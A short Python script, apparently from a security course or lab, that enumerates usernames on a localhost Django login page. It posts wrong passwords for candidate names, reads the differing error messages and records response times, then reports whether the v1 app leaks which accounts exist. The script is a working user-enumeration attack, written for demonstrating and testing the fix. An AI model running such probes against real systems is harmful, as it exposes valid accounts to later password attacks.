#!/usr/bin/env python3
"""
ATAC 4.4 - User Enumeration
============================

Detecteaza ce useri exista in sistem pe baza diferentei de mesaj
(in v1) sau de timp de raspuns. In v2 mesajul si timpul sunt uniforme.

Folosire:
    python3 attacks/04_user_enumeration.py
"""
import requests
import re
import time

BASE = 'http://localhost:8000'
LOGIN = f'{BASE}/accounts/login/'

CANDIDATES = [
    'alice', 'bob', 'admin1', 'victim',           # exista (seed)
    'charlie', 'eve', 'mallory', 'unknown_user',  # nu exista
]


def get_csrf(session):
    r = session.get(LOGIN)
    m = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', r.text)
    return m.group(1) if m else None


def probe(username):
    s = requests.Session()
    csrf = get_csrf(s)
    t0 = time.time()
    r = s.post(LOGIN, data={
        'csrfmiddlewaretoken': csrf,
        'username': username,
        'password': 'definitely_wrong_password_xxxxx',
    }, headers={'Referer': LOGIN}, allow_redirects=False)
    elapsed = (time.time() - t0) * 1000

    # Look for the giveaway phrases
    body = r.text.lower()
    if 'user does not exist' in body:
        verdict = 'NO-SUCH-USER'
    elif 'wrong password' in body:
        verdict = 'EXISTS'
    elif 'invalid credentials' in body:
        verdict = '(uniform)'
    else:
        verdict = '?'
    return elapsed, verdict


def main():
    print('=' * 60)
    print('  ATTACK 4.4 - User Enumeration')
    print('=' * 60)
    print(f"  {'username':20s}  {'time(ms)':>10s}   verdict")
    print('  ' + '-' * 50)
    found = []
    for u in CANDIDATES:
        ms, v = probe(u)
        marker = '<-- EXISTS' if v == 'EXISTS' else ''
        print(f'  {u:20s}  {ms:10.1f}   {v} {marker}')
        if v == 'EXISTS':
            found.append(u)
    print()
    if found:
        print(f'  >>> VULNERABILITY CONFIRMED: enumerated users: {found}')
    else:
        print('  >>> SECURE: no enumeration possible (uniform responses).')


if __name__ == '__main__':
    main()
